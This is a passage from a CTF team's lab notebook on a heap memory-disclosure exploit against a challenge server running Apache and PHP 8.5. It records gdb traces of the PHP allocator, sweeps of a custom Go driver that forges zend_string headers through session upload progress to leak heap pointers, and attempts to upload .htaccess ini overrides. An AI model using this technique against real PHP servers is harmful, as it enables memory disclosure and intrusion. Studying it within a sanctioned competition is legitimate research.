| ulen | cookie | hits | verdict |
|---|---|---|---|
| 32 | 32 | 0 | short |
| 64 | 64 | 1 | near |
| 112 | 112 | 2 | near |
| 256 | 256 | 6 | near |
| 512 | 512 | 12 | near |
| 1024 | 1024 | 25 | LEAK |
| 2048 | 2048 | 50 | LEAK |
| 4096 | 4096 | 98 | LEAK |
| 8192 | 8192 | 98 | LEAK |

`cookie == ulen` exactly, and `hits` grows linearly with it. So the forged
word is read straight as the header length and the free-list class does not
select the outcome. Repeating the class table on the remote with
`-keepalive=false` (64, 112, 192, 320, 384, 448, 512, 1024, 2048, 3072, 4096)
still gives `cookie=32` everywhere. `ulen` is exhausted as an axis.

**New axis: where the forged header sits in the reused chunk.** `-foff` in
`bin/dgwsleak` shifts the `zend_string` header (the `len` store at 0x10 and the
`L` marker at 0x18) by N bytes. On the control, 6 pairs at `ulen=4096`:

| foff | cookie |
|---|---|
| 0 | 4096 (LEAK) |
| 4 | 32 |
| 8 | 32 |
| 12 | 0 |
| 16 | 0 |
| 24 | 103 (a partially forged length) |
| 32 | 32 |
| -8 | 0 |

The leak is offset sensitive, and a shift of 24 alone yields a 103-byte cookie,
so the chunk payload does not have to start exactly under the field. This
makes the placement of the forged header the live hypothesis for our
`libphp.so`, and `-foff` the knob to sweep on the remote.

Build note: `tmp/` is its own Go module (`tmp/go.mod`), so the driver builds
with `cd tmp && GOPROXY=off CGO_ENABLED=0 go build -ldflags "-s -w" -o
../bin/dgwsleak ./dgwsleak`.

---

## 108. The class-384 free list is never fed, so the header always carves fresh

`tmp/lab/trace8.gdb` breakpoints `_estrndup if $rsi == 324` and
`sapi_add_header_ex if $rsi == 324` and prints the words before the pointer.
One lab pair:

```
DUP324 src=0x7f9e6be78018
HDR324 data=0x7f9e6be79000 w-8=0x5656565656565656 w-16=0x5656565656565656 w-24=0x5656565656565656
DUP324 src=0x7f9e6be79000
```

Three facts. The header string is page aligned (`...e79000`) and its three
preceding words are filler payload, so there is no ZendMM size word next to
it: the chunk was carved at the front of a fresh region. The assembled line is
copied twice, once by `_estrndup` and once more from that destination (the SAPI
pool copy). The `_estrndup` source sits 0xfe8 bytes earlier, in the previous
region.

`tmp/lab/trace9.gdb` then breakpointed the size-specialized wrappers for one
pair:

```
F384 count: 0        # _efree_384 never called
F112 sample: (none)  # no _efree_112 with a size word > 0x200 at $rdi-8
```

So during a producer/consumer pair nothing at all is freed into the class the
header allocation pops from. That is the mechanism behind the flat
`cookie=32`: the corrupted chunk is pushed onto some other class list and the
header keeps carving fresh chunks from a new region.

Two consequences for the next step. First, the forged size must make the free
go through the same wrapper the header uses, so the pop side needs measuring:
log `_emalloc_384` together with the generic `_efree` during request shutdown
and see which wrapper releases the 324-byte string. Second, the class-112 size
word is not at `$rdi-8`, so the free-list link and size layout in this build
needs its own measurement before more `ulen` values are guessed.

gdb note: `gdb -batch ... -p $W | grep` fails with `ptrace: Operation not
permitted`, while the plain `gdb -q -iex 'set debuginfod enabled off' -p $W -x
<script>.gdb` in the foreground of the exec session attaches fine.

## 109. The leak is an ini question: `memory_limit` decides it

Two probes settled the allocator question, and one ini directive explains the
flat `cookie=32` on the remote.

**The two builds are geometrically identical.** `tmp/lab/trace11.gdb` captured
the header at `sapi_add_header_ex` in the lab and printed the words before the
payload. The payload is 32-byte aligned, and all eight words from -8 to -64 are
the previous chunk's filler. The alignment-derived block start
`((p & ~0x1f) - 16)` and its neighbours are filler too, so this build stores no
inline chunk-size word; the size class comes from segment metadata. The
container's own `libphp.so` (Debian, 25946384 bytes, versus our 25712880) shows
the same picture from `tmp/lab/trace11c.gdb` inside the container:

```
lab:       HDR p=0x7f3968679000 pmod32=0   m8..m64 = 0x5656...  (filler)
container: HDR len=6522 p=0x7f83586a8000 pmod32=0 m8..m48 = 0x5656...
```

Both exports carry the same 30 size classes (`8 ... 3072`, no 352) plus
`_efree_huge`/`_efree_large`, so the difference is not a different allocator
variant.

**Four candidate causes were eliminated** by making the control behave like the
remote, one variable at a time:

| Axis tested | How | Result |
| --- | --- | --- |
| Page output size | Served the live 3431-byte Santa page from the control as `/live.php` | still `cookie=4096 LEAK` |
| mod_deflate | `a2enmod deflate` plus graceful restart | still `LEAK` |
| TLS | New `tmp/dgwstls` Go TLS front in front of the control, driven without `-plain` | still `LEAK` |
| PHP build | Container's `libphp.so` into the lab (`tmp/lab/libphp-distro.so`, `cmplive2.conf`, port 8371) | still `cookie=32` |
| Apache module set | `cmplive3.conf`, port 8372, loads the container's 20 modules instead of 6 | still `cookie=32` |

**What decides it is `memory_limit`.** The lab `.htaccess` had been carrying 41
guessed `php_value` lines; the control runs php2shell's `docker/php.ini`, which
sets `memory_limit = 8M`. Replacing the 41 lines with that ini's eleven
directives made the lab leak with the remote's own `libphp.so`:

```
pair=0 ka=false huge=12M n=841 prod=200 cons=200 cookie=4096 mode=0x7fdef3c00000 hits=98 LEAK
```

Only `memory_limit` was needed to flip it. With everything else from that
eleven-line set, the curve at `huge=12` is

```
2M 4M 6M 8M 12M 16M 24M   -> cookie=4096 LEAK
32M 64M 128M 256M 512M    -> cookie=32
```

and the boundary moves with the upload size, which is the request-side lever:
at `memory_limit 32M` the leak returns from `huge=24` upward
(`6,8,10,12,14,16,20 -> 32`, `24,28,32 -> 4096 LEAK`). So the rule couples the
two: the big `session.upload_progress` arData string and the allowed heap must
be in the same range, and a large `memory_limit` needs a proportionally large
`-huge`.

That is the reason the remote has been inert: every remote run so far used
`-huge 12`. `-huge` is now the axis to sweep against the instance.

Tools and files added in this stretch:

- `challenges/Den_gode_gamle_web_server/tools/go/dgwsleak`: new `-body <prefix>` writes the last pair's producer and
  consumer response bodies to `<prefix>.pro`/`<prefix>.con`. The live consumer
  body is the static 1998 Santa page (`Content-Length: 3431`,
  `Server: Apache/2.4.66 (Ubuntu)`, `X-Powered-By: PHP/8.5.11`), with no
  `var_dump`, so stage 1 really is visible only in `Set-Cookie`.
- `tmp/dgwstls/main.go` -> `bin/dgwstls`: in-memory self-signed ECDSA TLS front
  (`-listen 127.0.0.1:8443 -upstream 127.0.0.1:8088`) so the control can be
  driven over HTTPS like the instance.
- `tmp/lab/cmplive2.conf` (port 8371, distro module) and `tmp/lab/cmplive3.conf`
  (port 8372, container's module set), `tmp/lab/libphp-distro.so`,
  `tmp/lab/trace11c.gdb` (container variant logging to `/tmp/gdb.log`).
- The control container now runs with `--cap-add=SYS_PTRACE` and has `gdb` and
  `binutils` installed; recreate with the four php2shell mounts plus
  `-p 127.0.0.1:8088:80`.
- `tmp/lab/htdocs/.htaccess` is now the eleven control directives;
  `memory_limit`, `post_max_size` and `upload_max_filesize` are the ones being
  swept, and Apache re-reads the file per request, so a limit sweep needs no
  restart.

## 110. Remote knob map: memory_limit is the only stage-1 discriminator so far (19:00Z)

Remote instance `den-gode-gamle-web-server-8c26bda6ba880cb3-ctf...:1337`, TLS +
HTTP/1.1 keep-alive, one pair per probe, `-ulen 1024` unless noted.

- Dense `-huge` ladder, all `cookie=32 mode=0x0 hits=0` (no leak): 8, 10, 12, 14,
  16, 17, 21, 26, 32, 40, 48, 50, 56, 63, 64, 72, 79, 80, 88, 96, 98, 104, 112,
  120, 123, 128, 136, 144, 152, 154, 160, 176, 192, 208, 224, 240, 256, 288, 300,
  320, 375, 469, 512, 586, 640, 732, 768, 915. At 1144 the producer got
  `prod=413` then a broken pipe, so `post_max_size` is roughly 1 GiB.
- `-foff` 8, 16, 24, 32, 40, 48, 56: all `cookie=32`. So the reused chunk always
  presents its length word at the same offset, never a shifted one.
- `-ulen` 64, 256, 2048, 4096, 16384, 65536: all `cookie=32` (ulen only sets what we
  read back, it never changes placement).
- `-n` 1237, 1500, 2000, 3000 at huge 12: all `cookie=32`; `-fill` 6 to 100000 also
  all `cookie=32`; `-predup` 2/3/5, `-warmup`, `-rotate` all `cookie=32`.
- `-show` on a non-leaking pair prints a plain 32-hex session id, both remote and
  lab, so `cookie=32` means the header buffer was refilled with a fresh id rather
  than holding the freed arData.

Lab map at `memory_limit = 128M` (port 8370, our `libphp.so`, 144 cells of
huge x n x fill):

- Leaks (with `hits=25`, `mode=0x7f...`) only at `n=841`, `fill=48` and
  `huge` in 96, 104, 112, 120, 128, 136, 144, 152, 160, 168 - that is
  `huge >= 0.75 x memory_limit`.
- `fill=16` gives `cookie=32` everywhere and `fill=200` gives `cookie=200`
  (`near`, no pointer bytes): the spray cell width decides which allocation
  reuses the freed header chunk.
- `n=1237` collapses to `cookie=0` for every huge.
- Lab map at `memory_limit = 8M`: `ulen` 64 through 65536 all leak, cookie length
  equals `ulen`, and hits scale about `ulen/42` up to 98. So `ulen` is a clean
  linear knob once the pair leaks.

Open question: the remote needs a `(huge, n, fill)` cell that never appears in the
`cookie=32` wall. Running now: remote `huge x fill` grid (28 x 11), remote
`huge x fill` coarse sweep, and remote `huge x n` sweep.

## 110. Remote knob map; the leak needs huge ≈ 0.75-1.0 x memory_limit

The lab (port 8370, the remote's own libphp.so) gives a clean rule for when the
header chunk reuses the freed arData: **the long cookie appears only when the
upload size sits near the memory_limit**, roughly 0.75-1.0 x it, inside a narrow
`-fill` window.

| memory_limit | leaking -huge values (MiB) |
|---|---|
| 8M | 2, 8 (hits 48, ulen 4096); also 3..7, 9, 10, 11, 12 |
| 128M | 96, 104, 112, 120, 128, 136, 144, 152, 160, 168 (fill 48, ulen 4096, hits 0) |
| 512M | 384, 448, 512 (fill 48) |
| 1280M (post_max 2G) | 960, 1000, 1024, 1280 (fill 48) |

Fine knobs at limit 8M, huge 8:

- `-fill` leaks only at 40, 44, 48, 52; 24/32 -> cookie=32, 56..88 -> 32, 96..120 -> 0.
- `-foff` leaks only at 0; 24/64/80/240 give `near` with cookie = 79+foff; the rest 32 or 0.
- `-ulen` is clean and linear: 64, 96, 256, 1024, 4096, 16384, 65536 all leak with
  cookie length = ulen, and hits ~ ulen/42 up to a cap of 98.
- `-n` 1, 211, 841, 1683, 3000 all leak at fill 48.

Remote, TLS, default knobs (-n 841 -fill 48 -ulen 4096), `-pairs 1`:

- `-huge` 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,20,21,24,26,32,40,48,50,56,63,64,
  72,79,80,88,96,98,104,112,120,123,128,136,144,152,154,160,176,192,208,224,240,256,288,
  300,320,375,384,469,512,586,640,732,768,915,960,1000,1020 -> **every one is
  `cookie=32 mode=0x0`**, i.e. a fresh 32-hex session id and no leak.
- `-fill` 6..500000 all give cookie=32, so the response header is always a fresh id.
- `post_max_size` caps around 1 GiB: `-huge` 1024 and above truncates the producer
  (`prod=413`, broken pipe).
- `-sname` length matters: `sname=S` (1 byte) flips several huge values to `cookie=0`,
  i.e. no Set-Cookie at all, still no leak.
- `session.sid_length` is another discriminator: with the lab set to 26 chars / 6 bits
  per char, huge 90..168 all report `cookie=26` (no leak) at fill 48, and a fill sweep
  8..256 at huge 96/112/128/144/160 found no leaking cell at all.

So the remote's ini shifts which allocation wins the freed header chunk, and the
`cookie=32` wall is not a memory_limit artefact but an allocation-class mismatch: the
`Set-Cookie` line lands in a size class the arData chunk never gets reused for.

## 111. No ini oracle; the wire headers; remote knob map completes

**No `phpinfo()` page.** Only `/index.php` answers 200; `/phpinfo.php`, `/info.php`,
`/php_info.php`, `/pi.php`, `/phpini.php`, `/config.php`, `/server-status`, `/uploads`,
`/upload.php`, `/file.php` all return 404, so the ini has to be inferred, not read.

**Response headers, read raw with `bin/dgwshead` (new tool, `tmp/dgwshead/`):**

    HTTP/1.1 200 OK
    Server: Apache/2.4.66 (Ubuntu)
    X-Powered-By: PHP/8.5.11
    Vary: Accept-Encoding
    Content-Length: 3431
    Keep-Alive: timeout=5, max=100      (max=99 on the second request)
    Connection: Keep-Alive
    Content-Type: text/html; charset=UTF-8

A minimal pair (session field + progress field + file part) gets **no `Set-Cookie` at
all** on either request; the header only appears with the full driver shape (1001
producer fields, 841 consumer fields, forged buffer). So `Set-Cookie` presence is itself
a signal about the request shape, not just about the session.

**Remaining remote axes, all `cookie=32 mode=0x0` at `-pairs 1`:**

- `-n` 1, 211, 421, 841, 1683, 3000, 6000 at `-huge` 96, 112, 128.
- `-foff` 0, 32, 64, 96, 128, 160, 192, 224, 256, 288, 320, 384, 448, 512, 640, 768, 1024
  at `-huge` 96, 112, 128 (`tmp/foffbig.tsv`).
- `-ulen` 64 … 1048576 at `-huge` 12 and 384.
- `-fill` 40, 44, 52 at `-huge` 512, 768, 1024; `-huge` 1024 and above now gives
  `prod=413` with a broken pipe, so ~1 GiB is the body cap.

**Out-of-memory boundary:** `cookie=0` starts between `-fill` 125000 and 175000 at
`n=841`, i.e. 105-146 MB of live field strings plus the upload buffer. That points at
`memory_limit` 128M on the remote, and the lab's 128M band (huge 96…168) is the one that
leaks - yet it does not leak remotely.

**The ruler `.htaccess` is a lab instrument, not the remote's config.**
`solver/lab/htdocs/.htaccess` sets 33 directives to 32-character marker strings
(`AAAAAAAA0123456789ABCDEF` for `session.name`, `LLLLLLLL…` / `MMMMMMMM…` for the
upload-progress prefix/name, and so on) so a leaked string can be attributed to the ini
key it came from. Applied to the live-loaded lab it makes every request fatal, because
`session.serialize_handler "CCCCCCCC0123456789ABCDEF"` is not a real handler:

    Fatal error: PHP Request Shutdown: Serialization handler "CCCCCCCC0123456789ABCDEF" cannot be found

so the remote cannot be using that value; it needs one of `php`, `json` or `php_binary`.
The driver now takes `-pname` as well as `-sname` so both markers can be replayed.

**TLS is not the discriminator:** with the eleven-directive config the same cells behave
the same over the TLS front (127.0.0.1:8444) and over plain HTTP (8370).

## 112. Keep-alive was the lab's fake wall; the real leak surface is huge >= memory_limit/2

**`KeepAlive Off` in `tmp/lab/cmplive.conf` made the lab look dead.** The producer's
response carries `Connection: close`, so the consumer ran on a fresh connection and the
arData entry was no longer live: every cell read `cookie=0 perr=EOF`, or `cookie=32` with
the base ini. With

    KeepAlive On
    MaxKeepAliveRequests 2000
    Timeout 30

the leak returns immediately, at `-huge 8 -n 841 -fill 48 -ulen 4096 -pairs 1`:

    prod=200 cons=200 cookie=4096 mode=0x7f45f0200000 hits=98 LEAK

Any future lab result must therefore be taken with keep-alive on; earlier
"cookie=32 everywhere" lines from this session are artefacts.

**Corrected leak surface** (`-n 841 -fill 48 -ulen 4096 -pairs 1`, `post_max_size` and
`upload_max_filesize` 2G so nothing truncates, `tmp/limitband.tsv`). The rule is simply
**`-huge` at least about half `memory_limit`, up to the post cap** - not the
0.75-1.0x window recorded earlier, which was measured with keep-alive off:

| `memory_limit` | leaking `-huge` (MiB) |
|---|---|
| 8M | 2, 4, 8, 16, 32, 64, 128, 256, 512 |
| 16M | 16, 32, 64, 128, 256, 512 |
| 32M | 32, 64, 128, 256, 512 |
| 64M | 64, 128, 256, 512 |
| 128M | 128, 256, 512 |
| 256M | 256, 512 |
| 512M | 512 |
| 1024M | 1020 |

Read the other way: at the remote's ~1 GiB post cap, a `memory_limit` up to about 2 GiB
must leak somewhere in `-huge` 1..1020, so the remote's flat `cookie=32` implies a limit
above that, or a request-shape mismatch.

**`max_input_vars` is not the discriminator:** 100, 250, 500, 1000, 2000 and 5000 all
keep the `huge 128` leak.

**PHP 8.5 has no `json` session serialize handler**, so only `php` and `php_binary` are
live candidates for the remote; the error log says
`Fatal error: PHP Request Shutdown: Serialization handler "json" cannot be found`.

**New driver knob `-pvlen`** (posted upload-progress value length, which is part of the
serialized session key and so sizes the chunk that reuses the freed slot). At
`-huge 8 -fill 48` in the lab it flips the outcome outright:

| `-pvlen` | 3 | 8 | 16 | 24 | 32 | 48 | 64 | 96 | 128 |
|---|---|---|---|---|---|---|---|---|---|
| result | LEAK | LEAK | LEAK | LEAK | near 48 | near 48 | near 48 | near 48 | LEAK |

Mirrored into `solver/dgwsleak/main.go`.

**Remote session-name length sweep is uninformative**: `-sname` lengths 8..40 all return
200/200 and `cookie=0`, which only means the driver looked for the renamed cookie.

## 113. Clean leak-surface map (`-huge` lower bound vs `memory_limit`, ulen axis)

All cells `-n 841 -fill 48 -pairs 1`, `post_max_size`/`upload_max_filesize` 6G, keep-alive
on. `tmp/highband.tsv` (the earlier 2G/3G/4G rows in `tmp/limitband.tsv` were taken while a
second grid was rewriting `.htaccess` at the same time, so read the clean file):

| `memory_limit` | leaking `-huge` (MiB) |
|---|---|
| 8M | 2, 4, 8, 16, 32, 64, 128, 256, 512 |
| 16M | 16, 32, 64, 128, 256, 512 |
| 32M | 32, 64, 128, 256, 512 |
| 64M | 64, 128, 256, 512 |
| 128M | 128, 256, 512 |
| 256M | 256, 512 |
| 512M | 512, 1020, 2048, 3072, 4096 |
| 1024M | 1020, 2048, 3072, 4096 |
| 2048M | 2048, 3072, 4096 |
| 3072M | 2048, 3072, 4096 |
| 4096M | 3072, 4096 |

So the surface is a lower bound: `huge` >= about `memory_limit/2`, with no upper cutoff as
long as the post size allows. At the remote's ~1 GiB post cap (`huge` 1024+ gives `prod=413`)
that means any `memory_limit` up to roughly 2 GiB has to leak somewhere in `huge` 1..1020,
yet the remote is flat `cookie=32` over that whole range. Either its limit is above ~2 GiB,
or something about the request shape never lets the freed `arData` be reused there.

**`-ulen` behaves as a clean knob** (`-huge 1020`, `memory_limit 1024M`): the returned cookie
length equals `ulen`, and quality rises with it - `ulen` 16 gives `cookie=16 hits=0`, 64/128/256/512
give `near` with `hits` 1/2/6/12, and 1024 and above give `LEAK` (`hits` 25 at 1024, 99 at
4096..262144, 141 at 1 MiB). So the serialized progress entry is what reuses the freed chunk,
and it needs to be at least ~1 KiB for the read to reach real heap pointers.

Remote sweeps run this session, all `cookie=32 mode=0x0`: `-ulen` 256..262144 at `huge`
128/512/1020, `-pairs` 3/8/20/50, `-pvlen` 1..256 at `huge` 8/32/96/128, and a fine `-fill`
window 36..56 across the 128M band. The `-ulen` and `-pvlen` axes are the two that change the
size class of the reusing allocation, so the remote not responding to either is the strongest
remaining signal that its session serialization differs from the lab's `php` handler.

## 114. What `cookie=32` means, and the flag-recovery backlog

**The remote sends no `Set-Cookie` at all.** `bin/dgwshead` on a live pair shows both the
producer and the consumer answering with only `Date`, `Server: Apache/2.4.66 (Ubuntu)`,
`X-Powered-By: PHP/8.5.11`, `Vary: Accept-Encoding`, `Content-Length: 3431`,
`Keep-Alive: timeout=5, max=100/99`, `Connection: Keep-Alive`, `Content-Type`. The 32 the
driver reports as `cookie=` is read from the consumer's body, and 32 is exactly the length of
a plain PHP 8.5 session id. So `cookie=32 mode=0x0` is the un-leaked baseline, and the number
only becomes interesting when it tracks `-ulen`.

**`index.php` is 105 lines of pure static HTML** - no `<?php`, no `$_SESSION`, no `ini_*`
calls. Everything about the session comes from `php_value` directives, which confirms the
ruler approach: the page text is an ini oracle, and the echoed session id is the leak.

**`-ulen` is the size-match knob** (`-huge 1020`, `memory_limit 1024M`, clean run): the
returned value length equals `-ulen` exactly, and quality climbs with it - 16 gives `hits=0`,
64/128/256/512 give `near` with `hits` 1/2/6/12, and 1024 and above give `LEAK` (`hits` 25
at 1024, 99 at 4096..262144, 141 at 1 MiB). The remote is being swept over
`-ulen` 1024..1 MiB crossed with `-huge` 2..512 in `tmp/remulen.tsv`, which pairs the two
knobs that matter for the first time.

**Flag-recovery backlog (10 Discord, 15 Smugkig, 17 PostNordpolen 1) is API-blocked.**
`/api/v1/challenges/<id>` returns name, value and description but no flag text;
`/api/v1/challenges/<id>/solutions` is 404, and `/api/v1/flags?type=standard` and
`/api/v1/submissions` both answer the HTML shell. Those three flags stay recorded only as
"submitted and correct" in section 46.

## 115. Remote sweeps keep coming back flat; new axes added

Remote sweeps launched this stretch, all reporting `cookie=32 mode=0x0` so far (one probe
per cell, `-pairs 1`):

| axis | values | where |
|---|---|---|
| `-ulen` (progress value length) | 16 .. 1 MiB | `tmp/remulen.tsv` |
| `-pvlen` (posted progress value, sizes the reusing chunk) | 1 .. 256 | running |
| `-fsize` (uploaded file part) | 1 .. 8 GiB | `tmp/remfs.tsv`, `tmp/remfsbig.tsv` |
| `-foff` (forged header shift) | 0 .. 4096 | `tmp/remfoff.tsv` |
| `-n` (consumer fields) | 1 .. 6000 | running |
| write pacing `-chunk` x `-delay` | 4 KiB..4 MiB x 0/5/25 ms | running |
| `-keepalive=false` (own connection per request) | huge 8..1020 | running |

Two driver knobs added since the last note, both mirrored into
`solver/dgwsleak/main.go`: `-fsize` and `-fname`, which size and name the `$_FILES` part of the
producer. The page prints `fp as $fp`, so that upload's file pointer is live in the request,
and its length is another allocation competing for the freed `arData` slot. Lab check at
`-huge 1020`, `memory_limit 1024M`: every `-fsize` from 1 B to 4 MiB leaks identically
(`cookie=4096 hits=98`), so the file part is not a discriminator in the lab, but it is a
dimension the remote has never been probed on.

Two lab controls that narrow the "what is different remotely" question:

- `session.upload_progress.freq` crossed with `min_rate` (five freq x four min_rate at the
  `huge 1` no-leak baseline) never starts a leak, so the progress-update granularity is not
  the discriminator.
- At `memory_limit 4096M` with `-huge 1020`, raising `-ulen` from 4 KiB to 1 GiB stays flat,
  which matches the lower-bound rule in section 113: at a 4 GiB limit nothing below
  `huge 3072` leaks, however large the leaked string is. The remote's post cap is ~1 GiB
  (`prod=413` from `huge 1024`), so a 4 GiB limit would be unreachable there.

## 116. The uploaded `.htaccess` had no directives in it, plus two driver fixes

Two instrumentation faults explain why every remote row so far reads `cookie=32 mode=0x0`.

**`-t` is not a flag.** The driver spells the per-request deadline `-timeout`. Sweeps that
passed `-t 100s` printed Go's usage text and the shell captured the last usage line as the
result, so those rows carry no measurement at all. Affected tables: `tmp/rempl.tsv` (the first
run) and the cold-heap run. Both were re-run with `-timeout`; the re-run pairing `-pvlen`
{3,64,1024,8192,65536} against `-ulen` {64,4096,65536} is flat at `cookie=32`, 15 rows in
`tmp/rempl.tsv`.

**The `$_FILES` part carried no ini text.** `producerParts()` builds the file part as
`bytesN(fileSize, 'F')`, so an upload with `-fname .htaccess` wrote a file of `F` characters.
Apache read that as unrecognised directives and ignored it. Every ini sweep in sections
113-115 therefore ran against one fixed remote configuration, and the `memory_limit` rows in
`tmp/remhighband.tsv` and `tmp/rembigpost.tsv` are that one config measured many times, not a
varied axis.

`-ffile <path>` now reads the file part's bytes from a local file, and `fileBytes()` pads with
`F` when `-fsize` exceeds the text, so one part can carry directives and size the heap at the
same time. Added to `challenges/Den_gode_gamle_web_server/tools/go/dgwsleak/main.go` and mirrored to
`challenges/Den_gode_gamle_web_server/solver/dgwsleak/main.go`.

Measured with the corrected driver against the recreated instance:

| axis | accepted | rejected |
| --- | --- | --- |
| `big` field with 64 B file part | `huge` 1 ... 1020 (`prod=200`) | 2048 ... 6144 (`prod=413`), 8192 (`prod=0`, broken pipe) |
| file part with `huge 1020` | 64 B ... 4 MiB | 8 MiB (`prod=413`) |

The pending run `tmp/remoteini2.tsv` uploads a real ini (`memory_limit 4096M`,
`post_max_size 9G`, `upload_max_filesize 9G` plus one session directive) and then probes at
`huge 256` and `huge 1020`. The session directives under test are `serialize_handler`
(`php`, `php_binary`, `php_serialize`), `upload_progress.cleanup` (0 and 1),
`use_strict_mode 0`, and `sid_length` 22 and 40. An earlier single-request version of this
sweep failed with `prod=413` because the ini uploaded inside a request only governs the *next*
request, which is why the run is two-phase.

Not yet checked: whether the remote's response header actually changes when the ini carries
`php_value default_charset "ISO-8859-15"`. One probe after an `-ffile` upload still reported
`Content-Type: text/html; charset=UTF-8`, so the ini may be landing outside the vhost's
`DocumentRoot`, and the whole ini axis may still be inert.

## 117. The lab's php.ini is a real discriminator; the remote request cap is Apache's

**Only `/index.php` is served.** Ten candidate paths were probed with a small pair each:
`/index.php` answers 200 for both producer and consumer, and `/cfg.php`, `/heap.php`,
`/index.html`, `/phpinfo.php`, `/admin.php`, `/upload.php`, `/files/`, `/static/` and
`/assets/` all answer 404. An uploaded `zzzprobe.txt` also 404s, so uploaded files are not
served back at their name. The single script is the same static HTML page the lab serves, so
there is no second allocation pattern to borrow from another script.

**The ~1 GiB request cap is Apache's, not PHP's.** With the uploaded ini carrying
`post_max_size 9G` and `upload_max_filesize 9G` the accepted `big` field still stops at
`-huge 1020` (`prod=200`), 2048 through 6144 give `prod=413`, and 8192 gives `prod=0` with a
broken pipe. The file part is accepted from 64 B to 4 MiB and 413s at 8 MiB. Because the 413
boundary does not move when the ini raises both PHP limits, it is the front end's
`LimitRequestBody` at about 1 GiB. That caps the reachable heap at roughly 1 GiB per request
unless the ini can be made to apply to `post_max_size` on the Apache side too.

**The remote ini sweep is flat across every session directive.** The two-phase run
(`tmp/remoteini2.tsv`) uploads an ini of `memory_limit 4096M`, `post_max_size 9G`,
`upload_max_filesize 9G` plus one session directive, waits for it to land, then probes at
`-huge 256` and `-huge 1020`. Rows so far: `serialize_handler` `php`, `php_binary` and
`php_serialize`, and `upload_progress.cleanup` 0, all `cookie=32 mode=0x0 hits=0`.

**Two more remote axes came back flat.** Matching the consumer's serialized size to the
producer's session size (`tmp/remmatch.tsv`, `-fill` chosen per row so the serialized length
equals `-pvlen` and `-ulen`, sizes 4096, 16384, 40960, 65536, 131072 at `-huge 1020`) gives
`cookie=32` in all five rows. The lab's default shape, never tried remotely with the
corrected driver (`tmp/remdefault.tsv`, `-huge` 8, 12, 16, 24, 32, 48, 64, 96 at `-n 841`,
`-ulen 4096`), is also `cookie=32` throughout.

**The lab's `php.ini` changes the leak, so it is the strongest untested remote axis.** The lab
had no ini at all and ran on PHP's built-in defaults. Added `tmp/lab/php.ini`, which mirrors
`php.ini-production` for the settings that matter here (`memory_limit 4096M`, `post_max_size`
and `upload_max_filesize` 9G, `output_buffering 4096`, `expose_php Off`, `session.gc_divisor
1000`, `session.sid_bits_per_character 4`, `upload_progress.freq 1%`, `min_freq 1`, `cleanup
On`, prefix `upload_progress_`, name `PHP_SESSION_UPLOAD_PROGRESS`), and wired it in with
`PHPIniDir "/home/lak/projects/nc3ctf/tmp/lab"` in `tmp/lab/cmplive.conf` plus a restart.
Same known-good shape (`-huge` at `-n 841 -ulen 4096`, `memory_limit 4096M` from the control
`.htaccess`):

| `-huge` (MiB) | no ini | with `php.ini` |
| --- | --- | --- |
| 1020 | LEAK (`cookie=4096 hits=99`) | `cookie=32` |
| 2048 | LEAK | `cookie=32` |
| 3072 | LEAK | `cookie=0` |
| 4096 | LEAK | `cookie=0` |

So one of the ini's settings moves the leak band, and the remote's flatness is consistent with
the remote running such an ini. `tmp/inibisect.sh` now varies one directive at a time on top
of the control through `.htaccess` (Apache re-reads it per request, so no restart is needed)
and writes `tmp/inibisect.tsv`; `tmp/iniband.sh` re-maps `-huge` against `memory_limit` under
the ini into `tmp/iniband.tsv`.

The first bisect run was confounded: it copied `tmp/lab/.htaccess.base`, which no longer
existed, so every row ran with a single-directive `.htaccess` and all sixteen rows reported
`cookie=0`. The control was rewritten to the ten known directives and the script now copies
`tmp/lab/.htaccess.ctl` as its base, so a row is the control plus exactly one candidate.

**Flag backlog has a person attached, not an API endpoint.** `/api/v1/challenges/<id>` returns
`value`, which is the point value (Discord 15, Smugkig 100, PostNordpolen 1 initial 1000
current 130), not the flag text, and `/solutions`, `/flags` and `/submissions` return the HTML
shell. The writeups for Smugkig and PostNordpolen 1 both record "Flag recorded by teammate
Allan; not re-extracted locally", so those three flags (10, 15, 17) come from Allan rather
than from the platform API. The repo's notes and writeups hold 21 distinct `NC3{...}` strings
for the other solved challenges.

## 118. A clean restart restores the leak; three earlier tests were void, and the ini file's presence is a real switch

**Three confounds were all in the same place: the restart.** `cmplive.conf` sets `PidFile`,
and inside the exec sandbox httpd's own pid is `2`, which is what the file holds. `kill $(cat
tmp/lab/cmplive.pid)` and `kill -USR1 $(cat ...)` therefore signalled an unrelated process in
the calling shell (the shell exited 143 and 138) and left the running httpd alone. So
`MaxRequestWorkers 64` to `1`, `MaxConnectionsPerChild 0`, and emptying `php.ini` were all no
ops: they never took effect. Restart the lab by terminating its exec session, which owns the
httpd, and starting the launcher again.

**With genuine restarts, the state that leaks is: no `php.ini` at all.** Control
`tmp/lab/htdocs/.htaccess` unchanged (`memory_limit 512M`, `post_max_size 600M`,
`upload_max_filesize 600M`, `session.save_path /tmp`, `use_strict_mode 0`, `use_cookies 1`,
upload progress on with cleanup on), `MaxRequestWorkers 1`, `MaxConnectionsPerChild 0`,
`-n 841 -ulen 4096`:

| server ini state | `-huge` 512 | 1020 | 2048 | 3072 | 4096 |
| --- | --- | --- | --- | --- | --- |
| `PHPIniDir` + empty `php.ini` | `cookie=32` | `cookie=32` | `cookie=32` | `cookie=32` | `cookie=32` |
| no `PHPIniDir`, no file | **LEAK** `cookie=4096 hits=98` | **LEAK** | **LEAK** | | |

An empty ini should be the same as PHP's compiled defaults, so what matters is that PHP opens a
file at all, not one particular directive. The current known-good lab baseline is `PHPIniDir`
deleted from `tmp/lab/cmplive.conf` with no `tmp/lab/php.ini`.

**Session save path does not matter.** `session.save_path` set to `/nonexistent-rw` still gave
`LEAK cookie=4096 hits=98` on the first repeat. `session.use_strict_mode` does matter: `1`
gives `cookie=0` (a fresh short id), `0` gives the leak.

**`MaxKeepAliveRequests 100` does not explain the remote.** The live instance answers with
`Keep-Alive: timeout=5, max=100`, so a `-n 841` run is recycled nine times over, while the lab
ran on `2000`. Setting the lab to `100` and restarting kept `LEAK cookie=4096 hits=98` at
`-n 841`, so connection recycling is not the blocker.

**Remote headers have no `Set-Cookie` at all.** One raw exchange at `-huge 8 -n 2` shows both
responses as `HTTP/1.1 200 OK`, `Server: Apache/2.4.66 (Ubuntu)`, `X-Powered-By: PHP/8.5.11`,
`Vary: Accept-Encoding`, `Content-Length: 3431`, `Connection: Keep-Alive`, and no `Set-Cookie`
line, while the driver still measures a 32-character cookie. The 32-character value therefore
comes from a response other than the two the tool prints, and stage 1 has never been observed
remotely.

